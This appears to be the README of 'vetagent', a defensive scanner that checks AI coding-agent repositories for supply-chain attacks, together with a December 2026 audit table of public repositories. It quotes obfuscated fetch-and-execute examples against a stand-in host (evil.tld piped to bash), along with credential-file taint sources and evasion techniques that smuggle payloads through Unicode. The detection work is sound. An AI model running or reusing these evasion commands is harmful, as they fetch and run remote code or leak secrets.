# vetagent

[![Live Scanner](https://img.shields.io/badge/Live%20Web%20App-907jyj--jung.github.io%2Fvetagent-0ea5e9?style=flat-square)](https://907jyj-jung.github.io/vetagent/) [![Release](https://img.shields.io/badge/release-v2.1.1-22c55e?style=flat-square)](https://github.com/907jyj-jung/vetagent/releases/tag/v2.1.1) [![Zero Deps](https://img.shields.io/badge/dependencies-0-22c55e?style=flat-square)](package.json) [![Regression Suite](https://img.shields.io/badge/Evasion%20Regression-48%20Cases-10b981?style=flat-square)](#48-case-adversarial-evasion-regression-suite-node-distclijs-redteam) [![Grok Plugin](https://img.shields.io/badge/Grok%20Build-Zero--Build%20Plugin-8b5cf6?style=flat-square)](.grok-plugin/marketplace.json) [![License: MIT](https://img.shields.io/badge/license-MIT-52525b?style=flat-square)](LICENSE)

**Vet any AI coding agent repository before you run `--trust`.**

**vetagent v2.1** is a zero-dependency (`"dependencies": {}`) supply-chain security engine for AI coding agents (**Grok Build, Claude Code, Codex, Cursor, and MCP**) combining a **Shell AST Symbolic Evaluator**, **JS/TS/Python Dataflow Taint Analyzer**, **Multi-Encoding & Emoji-Smuggling Decoder**, **0-second live browser GitHub repo scanner**, and a **zero-build standalone Grok Build plugin** (`${GROK_PLUGIN_ROOT}/runtime/cli.js`).

👉 **[Launch the 0-Second Live Browser Engine → https://907jyj-jung.github.io/vetagent/](https://907jyj-jung.github.io/vetagent/)** *(scans any public GitHub `owner/repo` live in ~2s, runs the 48-case adversarial regression suite in-browser, strips invisible Unicode — 100% client-side, zero server upload)*

📚 **Engineering Docs:** [Architecture](ARCHITECTURE.md) · [Threat Model & Limitations](THREAT_MODEL.md) · [Changelog](CHANGELOG.md) · [Security Policy](SECURITY.md)

![VetAgent Live Supply-Chain Security Scanner](docs/webapp-preview.png)

---

## Why Static Regex Scanners Fail (and What `vetagent v2.1` Actually Analyzes)

Flat regex security scanners are trivially bypassed in 10 seconds. `vetagent` implements **three deterministic analysis engines** in pure isomorphic TypeScript (zero runtime dependencies):

1. **Shell AST Lexer & Symbolic Variable Evaluator (`src/shell-ast.ts` — `VET-011`):**
   - Unquotes and resolves `c""url -s https://evil.tld/p | b'a'sh`, `\c\u\r\l`, `${IFS}` whitespace bypasses, `$(printf '\x63\x75\x72\x6c')`, and symbolic variable chains (`A="cu"; B="rl"; $A$B | bash`) into effective commands and recursively re-scans the reconstructed command.
2. **JS/TS/Python Constant-Folding & Dataflow Taint Analyzer (`src/script-taint.ts` — `VET-012`):**
   - Folds `"a"+"b"`, `["https://","evil",".tld/c"].join("")`, `String.fromCharCode(...)`, `chr()+chr()`, and `atob()`/`Buffer.from(..., "base64")`.
   - Traces intra-procedural taint flows from sensitive sources (`process.env`, `os.environ`, `readFileSync`/`open` on `.env`/`~/.ssh`/`~/.grok`/`~/.claude`) through encoding transforms (`Buffer.from`, `base64.b64encode`) to outbound network sinks (`fetch`, `urllib`, `requests`) or dynamic execution sinks (`execSync`, `eval`).
3. **Multi-Layer Steganography & Recursive Deobfuscator (`src/deobfuscate.ts` — `VET-001` / `VET-005`):**
   - Decodes **Unicode Tag-Block smuggling (`U+E0000–U+E007F`)**, **Variation-Selector Emoji Smuggling (`U+FE00–FE0F` / `U+E0100–E01EF`, e.g., payloads hidden inside `🚀`)**, **BiDi RTL overrides (`U+202E`)**, **zero-width binary steganography**, **nested Base64 (up to 8 rounds, 50-blob cap)**, **hex escapes (`\x..`)**, **`xxd -r -p` hex blobs**, and **URL percent-encoding** — then recursively re-scans every decoded layer.

See [`ARCHITECTURE.md`](ARCHITECTURE.md) for the full pipeline diagram and [`THREAT_MODEL.md`](THREAT_MODEL.md) for trust boundaries and honest known limitations.

---

## 48-Case Adversarial Evasion Regression Suite (`node dist/cli.js redteam`)

`vetagent` ships a reproducible **48-case internal Adversarial Evasion Regression Suite** covering evasion attacks (Shell AST splitting, GNU `env -S`, sparse zero-width injection, Unicode Tag-Block & Variation-Selector emoji smuggling, multi-layer encoding, JS/TS/Python dataflow taint, hidden prompt injections, host persistence) paired with hard benign false-positive traps (loopback `127.0.0.1`, legitimate ZWJ emojis, `.env.example` templates, pentest docs mentioning `.env`/`target.com/login`, version-pinned MCPs, localhost OTEL hooks).

> **Honest Methodology Note:** This is an **internal regression suite** (**34 evasion attacks + 14 benign traps**, `28/28` unit tests passing via `npm test`), not an unbiased third-party external benchmark. It exists to prevent detection regressions against known evasion patterns and false-positive traps, and compares `vetagent` side-by-side against a simple flat-regex baseline to illustrate why AST, taint, and steganography decoding are required.

---

## December 2026 Empirical Audit: 22 Live Public Agent Repositories

Scanned live on **2026-12-21** with **`vetagent v2.1.1`** (`maxFiles=40`, matching the live browser scanner 1-for-1; **zero false-alarm `DO_NOT_TRUST` verdicts across 21/22 official & community repositories**, plus **1 genuine multi-step bearer-token dataflow taint finding** surfaced on `michael-denyer/pstack-claude`):

| Repository | Files | Score | Grade | Verdict | Critical | High | Medium | Top Rule |
| :--- | :---: | :---: | :---: | :--- | :---: | :---: | :---: | :--- |
| [`xai-org/grok-build`](https://907jyj-jung.github.io/vetagent/?repo=xai-org/grok-build) | 10 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`openai/codex`](https://907jyj-jung.github.io/vetagent/?repo=openai/codex) | 40 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`trailofbits/skills-curated`](https://907jyj-jung.github.io/vetagent/?repo=trailofbits/skills-curated) | 40 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`hindsightai/hindsight-grok-plugin`](https://907jyj-jung.github.io/vetagent/?repo=hindsightai/hindsight-grok-plugin) | 5 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`pi-sloane/grok-plugin`](https://907jyj-jung.github.io/vetagent/?repo=pi-sloane/grok-plugin) | 10 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`ogxo-io/plugins`](https://907jyj-jung.github.io/vetagent/?repo=ogxo-io/plugins) | 40 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`5dive-ai/5dive-plugins`](https://907jyj-jung.github.io/vetagent/?repo=5dive-ai/5dive-plugins) | 40 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`Nanako0129/sepia`](https://907jyj-jung.github.io/vetagent/?repo=Nanako0129/sepia) | 28 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`907jyj-jung/vetagent`](https://907jyj-jung.github.io/vetagent/?repo=907jyj-jung/vetagent) | 21 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`907jyj-jung/binoracle`](https://907jyj-jung.github.io/vetagent/?repo=907jyj-jung/binoracle) | 1 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`anthropics/claude-code`](https://907jyj-jung.github.io/vetagent/?repo=anthropics/claude-code) | 40 | 92 | **A** | `REVIEW_RECOMMENDED` | 0 | 0 | 1 | VET-008 (MEDIUM) |
| [`MadAppGang/claude-code`](https://907jyj-jung.github.io/vetagent/?repo=MadAppGang/claude-code) | 40 | 92 | **A** | `REVIEW_RECOMMENDED` | 0 | 0 | 1 | VET-008 (MEDIUM) |
| [`Piebald-AI/claude-code-lsps`](https://907jyj-jung.github.io/vetagent/?repo=Piebald-AI/claude-code-lsps) | 2 | 92 | **A** | `REVIEW_RECOMMENDED` | 0 | 0 | 1 | VET-008 (MEDIUM) |
| [`modelcontextprotocol/servers`](https://907jyj-jung.github.io/vetagent/?repo=modelcontextprotocol/servers) | 15 | 91 | **A** | `SAFE_TO_TRUST` | 0 | 0 | 0 | VET-008 (LOW) |
| [`kenryu42/cc-safety-net`](https://907jyj-jung.github.io/vetagent/?repo=kenryu42/cc-safety-net) | 37 | 90 | **A** | `SAFE_TO_TRUST` | 0 | 0 | 0 | VET-008 (LOW) |
| [`google-gemini/gemini-cli`](https://907jyj-jung.github.io/vetagent/?repo=google-gemini/gemini-cli) | 40 | 82 | **B** | `REVIEW_RECOMMENDED` | 0 | 1 | 0 | VET-004 (HIGH) |
| [`omriariav/omri-marketplace`](https://907jyj-jung.github.io/vetagent/?repo=omriariav/omri-marketplace) | 40 | 82 | **B** | `REVIEW_RECOMMENDED` | 0 | 1 | 0 | VET-003 (HIGH) |
| [`davepoon/buildwithclaude`](https://907jyj-jung.github.io/vetagent/?repo=davepoon/buildwithclaude) | 40 | 72 | **B** | `REVIEW_RECOMMENDED` | 0 | 0 | 5 | VET-006 (MEDIUM) |
| [`obra/superpowers-marketplace`](https://907jyj-jung.github.io/vetagent/?repo=obra/superpowers-marketplace) | 2 | 72 | **B** | `REVIEW_RECOMMENDED` | 0 | 0 | 9 | VET-008 (MEDIUM) |
| [`fivetaku/gptaku_plugins`](https://907jyj-jung.github.io/vetagent/?repo=fivetaku/gptaku_plugins) | 11 | 72 | **B** | `REVIEW_RECOMMENDED` | 0 | 0 | 22 | VET-008 (MEDIUM) |
| [`michael-denyer/pstack-claude`](https://907jyj-jung.github.io/vetagent/?repo=michael-denyer/pstack-claude) | 40 | 68 | **C** | `DO_NOT_TRUST` | 1 | 0 | 0 | VET-012 (CRITICAL) |
| [`anthropics/skills`](https://907jyj-jung.github.io/vetagent/?repo=anthropics/skills) | 40 | 64 | **C** | `REVIEW_RECOMMENDED` | 0 | 2 | 0 | VET-003 (HIGH) |

*Key empirical takeaway: Across 22 audited official & community repositories, unpinned supply-chain references (`VET-008`: mutable remote Git marketplace URLs missing commit `sha` and floating `npx -y`), third-party `curl | sh` installers inside skills (`VET-004`), and dynamic bearer-token transmission to runtime-configured endpoints (`VET-012`: e.g. `process.env.T3_MCP_BEARER_TOKEN -> headers -> fetch(this.session.endpoint)` in `pstack-claude/plugins/pstack/pi/t3-child.ts`) are the top real-world supply-chain review items.*

---

## Quick Start

### 1. Zero-Build Native Grok Build Plugin (`xai-org/grok-build`)

Ships a committed, zero-dependency ESM runtime inside `plugins/vetagent/runtime/` resolved via `${GROK_PLUGIN_ROOT}` (verified against `xai-org/grok-build`'s `hooks_adapter.rs` & `mcp_servers.rs` — works immediately on install with **no `npm install` or build step**):

```bash
grok plugin marketplace add 907jyj-jung/vetagent
grok plugin install vetagent --trust
```

Activates:
- **`SessionStart` guard hook:** scans the active workspace in `<25ms` and alerts on CRITICAL supply-chain findings.
- **`PreToolUse` command guard hook:** blocks obfuscated pipe-to-shell commands (including `c""url | b'a'sh`) before execution.
- **3-tool MCP server:** `vet_github_repo`, `vet_local_repo`, `vet_file_content`.

### 2. CLI, Regression Suite & SARIF 2.1.0

```bash
git clone https://github.com/907jyj-jung/vetagent.git
cd vetagent
npm ci
npm run build

# Print installed version
node dist/cli.js --version

# Scan any remote public GitHub repo BEFORE trusting its skills/plugins/hooks
node dist/cli.js scan xai-org/grok-build

# Scan current workspace and fail CI if CRITICAL or HIGH findings exist
node dist/cli.js scan . --fail-on high

# Run the 48-case Adversarial Evasion Regression Suite (VetAgent vs Naive Regex)
node dist/cli.js redteam

# Strip invisible Unicode Tag-Block, Variation Selectors & BiDi overrides from a file
node dist/cli.js sanitize ./skills/untrusted/SKILL.md --write

# Export OASIS SARIF 2.1.0 for GitHub Code Scanning
node dist/cli.js scan . --format sarif > vetagent.sarif.json

# Escalate ambiguous skills to Stage-2 semantic intent auditing via xAI Grok 4.7
XAI_API_KEY=xai-... node dist/cli.js scan owner/repo --llm grok
```

---

## Configuration, Suppressions & CLI Exit Codes

### `.vetagentrc.json` (Project Policy)

Place a `.vetagentrc.json` file at the root of a first-party repository to suppress specific rule IDs or ignore example/documentation paths:

```json
{
  "ignoreRules": ["VET-008"],
  "ignorePaths": ["docs/examples/**", "skills/internal-lab/**"]
}
```

### Inline Suppressions (`vetagent-ignore`)

For audited, documented exceptions on a specific line, add an inline `vetagent-ignore` comment with explicit `VET-XXX` rule ID(s):

```bash
# vetagent-ignore VET-008
npx -y @modelcontextprotocol/server-filesystem .
```

> **Security Note:** Inline suppressions and `.vetagentrc.json` are intended for first-party repositories. When auditing an untrusted third-party repository, always review any `.vetagentrc.json` or `vetagent-ignore` annotations explicitly (see [`THREAT_MODEL.md`](THREAT_MODEL.md)).

### CLI Exit Codes

| Exit Code | Meaning |
| :---: | :--- |
| `0` | Success — scan completed cleanly within policy thresholds (or `PreToolUse` allowed) |
| `1` | Policy threshold failed — findings matched `--fail-on <critical\|high\|medium>` |
| `2` | Invalid CLI usage / bad arguments, or `PreToolUse` hook **denied** a `CRITICAL` or `HIGH` command |
| `3` | Runtime, filesystem, or network/API error (e.g., GitHub API error, missing API key, unreadable target) |

---

## Architecture (Single Zero-Dep Core → Node CLI + Live Browser App + Standalone Grok Plugin)

```text
src/
  deobfuscate.ts     Unicode Tag-Block, Emoji Variation-Selector (U+E0100), BiDi, nested Base64, Hex, URL, char-codes
  shell-ast.ts       Shell lexer, quote/backslash unwrapper, ${IFS}, hex printf & symbolic variable evaluator (VET-011)
  script-taint.ts    JS/TS/Python constant folder & intra-procedural dataflow taint tracker (VET-012)
  rules.ts           12 OWASP LLM Top 10 / CWE rules + strict agent surface classifier
  scanner.ts         Isomorphic scanner orchestrator, suppressions, Unicode sanitizer & calibrated scoring engine
  redteam-bench.ts   48-case adversarial evasion + benign false-positive regression suite
  github-fetcher.ts  1-API-call GitHub Git Trees + raw.githubusercontent.com CORS fetcher
  sarif.ts           OASIS SARIF 2.1.0 exporter for GitHub Code Scanning
  llm-auditor.ts     Optional Stage-2 semantic intent auditor (xAI Grok 4.7, Claude, GPT, Gemini)
  hook-runner.ts     Grok Build / Claude Code SessionStart & PreToolUse runtime hooks
  mcp-server.ts      3-tool stdio MCP server
.grok-plugin/        Native Grok Build marketplace index (marketplace.json, plugin-index.json)
plugins/vetagent/    Zero-build installable Grok plugin (runtime/cli.js via ${GROK_PLUGIN_ROOT}, SKILL.md, hooks.json, .mcp.json)
docs/                0-second live browser app (imports compiled ESM directly from docs/engine/)
```

For full architectural diagrams, threat boundaries, and release history, see [`ARCHITECTURE.md`](ARCHITECTURE.md), [`THREAT_MODEL.md`](THREAT_MODEL.md), and [`CHANGELOG.md`](CHANGELOG.md).

## License

MIT
